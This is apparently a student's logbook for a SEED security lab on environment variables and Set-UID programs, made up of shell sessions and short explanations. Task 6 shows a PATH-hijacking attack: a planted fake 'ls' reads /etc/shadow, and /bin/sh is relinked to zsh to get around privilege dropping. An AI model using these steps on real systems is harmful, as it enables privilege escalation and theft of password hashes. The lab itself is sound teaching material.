# Logbook 4 - Environment Variable and `SetUID`

## Task 1 - Manipulating Environment Variables

```bash
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ export EXAMPLE="hello world"
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ printenv EXAMPLE
hello world
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ unset EXAMPLE
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ printenv EXAMPLE
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
seed:x:1000:1000:SEED,,,:/home/seed:/bin/bash
```

With this, we have verified that the `bash` command `export` sets environment
variables and the command `unset` unsets environment variables.

## Task 2 - Passing Environment Variables from Parent Process to Child Process

```bash
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc myprintenv_child.c -o myprintenv_child
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc myprintenv_parent.c -o myprintenv_parent
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./myprintenv_child > child_env.txt
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./myprintenv_parent > parent_env.txt
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ diff child_env.txt parent_env.txt
49c49
< _=./myprintenv_child
---
> _=./myprintenv_parent
```

Since the only difference between the 2 files generated is the name itself, we
can assert that child processes inherit environment variables from parent
processes.

## Task 3 - Environment Variables and `execve()`

Before adding the `environ` it does not print anything.

```bash
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc myenv.c
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./myenv
```

After changing the invocation of `execve()` to include `environ`:

```bash
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc myenv.c -o myenv
[10/08/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./myenv
SHELL=/bin/bash
...
```

The command `execve()` executes a program by overwritten the current process
memory. This command never returns.

When running `execve()` with the `envp` argument as `NULL`, the current running
process is totally overwritten with the environmental variables being cleaned.
To ensure that the environment variables are passed to the process, we need to
pass the `environ` array as the `envp` parameter.

## Task 4 - Environment Variables and system()

```bash
[10/13/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./myenv > myenv.txt
[10/13/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./system_env > system_env.txt
[10/13/25]seed@VM:~/.../Environment_Variable_and_SetUID$ diff <(sort myenv.txt) <(sort system_env.txt)
24d23
< _=./myenv
34a34
> _=./system_env
...
```

The only difference between the parent and child process environments when using `system("/usr/bin/env")` is the order of the variable entries.

## Task 5 - Environment Variable and Set-UID Programs

```bash
[10/14/25]seed@VM:~$ cat txt
[10/14/25]seed@VM:~/.../foo$ ./foo > myfoo.txt
[10/14/25]seed@VM:~/.../foo$ sudo chown root foo
[10/14/25]seed@VM:~/.../foo$ sudo chmod 4755 foo
[10/14/25]seed@VM:~/.../foo$ export path="/bin:/usr/bin"
[10/14/25]seed@VM:~/.../foo$ export LD_LIBRARY_PATH="/home/seed"
[10/14/25]seed@VM:~/.../foo$ export WHATEVER="anything"
[10/14/25]seed@VM:~/.../foo$ ./foo > rootfoo.txt
[10/14/25]seed@VM:~/.../foo$ diff myfoo.txt rootfoo.txt
7a8
> WHATEVER=anything
16a18
> path=/bin:/usr/bin
```

Set-UID programs inherit most environment variables from the user's shell, including custom ones and `PATH`. However, `LD_LIBRARY_PATH` is typically ignored for security.

## Task 6 - The PATH Environment Variable and Set-UID Programs

```bash
[10/14/25]seed@VM:~$ cat txt
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ gcc vulnls.c -o vulnls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ sudo chown root vulnls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ sudo chmod 4755 vulnls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ echo -e '#!/bin/sh\necho "Dangerous code!!!"' > /home/seed/ls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ chmod +x /home/seed/ls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ export PATH="/home/seed:$PATH"
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ls
Dangerous code!!!
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./vulnls
Dangerous code!!!
```

By placing a malicious `ls` script in `/home/seed` and modifying `PATH`, the Set-UID program executes the user's script instead of the real `/bin/ls`. However, due to security measures in Ubuntu (like privilege dropping in `/bin/dash`), the script runs with normal user privileges, not root.

```bash
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ echo -e '#!/bin/sh\ncat /etc/shadow' > /home/seed/ls
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./vulnls
cat: /etc/shadow: Permission denied
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ sudo ln -sf /bin/zsh /bin/sh
[10/14/25]seed@VM:~/.../Environment_Variable_and_SetUID$ ./vulnls
root:!:18590:0:99999:7:::
daemon:*:18474:0:99999:7:::
...
```

By changing the "malicious code" to run a root-only command, we are able to see in practice that the pogram does not have enought permissions to execute it. By chaning the shell to `zsh` (that doen't have the countermeasure mentioned earlier), we are able to check that the program now has permissions to run commands as root.
